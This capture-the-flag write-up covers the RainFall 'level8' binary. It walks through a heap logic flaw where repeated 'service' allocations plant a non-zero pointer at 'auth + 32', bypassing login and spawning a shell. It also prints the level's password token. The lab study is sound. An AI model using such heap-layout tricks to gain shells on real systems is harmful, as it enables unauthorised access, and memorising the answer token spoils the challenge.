# Intro

This guide describes the process used to exploit a heap logic vulnerability in the `level8` executable. The vulnerability is caused by improper validation of heap memory offsets when checking authentication status.

The objective is to manipulate the heap layout so the program incorrectly interprets a non-zero heap pointer as a valid authentication flag, ultimately triggering `system("/bin/sh")`.

# Exploit

The `level8` binary contains a heap-based logic flaw involving two global pointers:

- `auth`
- `service`

The exploit abuses heap allocation behavior to place controlled heap data exactly where the program expects an authentication flag.

Because the program checks memory outside the allocated bounds of the `auth` structure, it becomes possible to:

- manipulate adjacent heap chunks
- influence authentication logic
- bypass access control
- trigger shell execution

---

# Type of Exploit

## Heap Logic Vulnerability

The vulnerability is caused by improper memory assumptions during authentication checks.

The program allocates only 4 bytes for the `auth` structure:

```c
auth = malloc(4);
```

However, during login, the binary accesses memory at:

```text
auth + 32
```

This means the program reads outside the originally allocated heap chunk.

Because heap allocations are sequential, later heap allocations can occupy this memory region, allowing the attacker to control the value read by the login check.

---

# Step by step

## Step 0 – Execute the Binary

Start the binary normally:

```bash
./level8
```

Initial output:

```text
(nil), (nil)
```

This indicates that both global pointers are initially unset.

---

## Step 1 – Allocate `auth`

Command:

```bash
auth
```

### Action

The program executes:

```c
malloc(4);
```

### Result

A small heap chunk is allocated.

Example:

```text
0x804a008, (nil)
```

The `auth` pointer now references a valid heap allocation.

---

## Step 2 – Allocate First `service`

Command:

```bash
service
```

### Action

The program executes:

```c
strdup("");
```

### Result

A new heap chunk is allocated after `auth`.

Example:

```text
0x804a008, 0x804a018
```

The heap begins to expand sequentially.

---

## Step 3 – Shift the Heap Layout

Command:

```bash
service
```

### Action

Another heap allocation is created through `strdup()`.

### Result

The newly allocated chunk lands exactly 32 bytes after `auth`.

Example:

```text
0x804a008, 0x804a028
```

This is the critical step.

Because the login routine checks memory at:

```text
auth + 0x20
```

the heap pointer stored by the second `service` allocation now occupies the memory location used as the authentication flag.

---

## Step 4 – Trigger Authentication Bypass

Command:

```bash
login
```

### Action

The program performs the following check internally:

```asm
mov 0x20(%eax), %eax
```

Where `%eax` contains the `auth` pointer.

This means the program reads:

```text
auth + 32
```

### Result

Since the heap pointer at that location is non-zero, the authentication check succeeds.

The program executes:

```c
system("/bin/sh");
```

---

# Assembly Breakdown

## `repz cmpsb`

The binary uses `repz cmpsb` for command parsing and string comparison.

### Register Usage

| Register | Purpose |
|---|---|
| `ESI` | User input buffer |
| `EDI` | Hardcoded command string |
| `ECX` | Number of bytes to compare |

### Behavior

```asm
repz cmpsb
```

The instruction compares bytes sequentially until:

- all bytes match
- or a mismatch occurs

If all compared bytes match, the Zero Flag (`ZF`) is set, indicating a successful command match.

This mechanism is used to detect commands such as:

- `auth`
- `reset`
- `service`
- `login`

---

# Final Exploit Walkthrough

```bash
level8@RainFall:~$ ./level8
(nil), (nil)

auth
0x804a008, (nil)

service
0x804a008, 0x804a018

service
0x804a008, 0x804a028

login
$ whoami
level9
```

---

# Summary Cheat Sheet

| Command | Action | Purpose |
|---|---|---|
| `auth [name]` | `malloc(4)` | Creates base heap allocation |
| `reset` | `free(auth)` | Clears authentication pointer |
| `service [str]` | `strdup(str)` | Manipulates heap layout |
| `login` | Check `auth + 32` | Triggers shell if non-zero |

---

# Why This Works

The exploit works because the program incorrectly assumes that an authentication flag exists 32 bytes after the `auth` allocation, even though only 4 bytes were allocated. By carefully manipulating heap allocations using repeated `service` commands, the attacker places a valid non-zero heap pointer exactly at the memory location checked during login. Since the program only checks whether the value is non-zero, the authentication condition succeeds and execution reaches `system("/bin/sh")`.

# Pass

```text
c542e581c5ba5162a85f767996e3247ed619ef6c6f7b76a59435545dc6259f8a
```

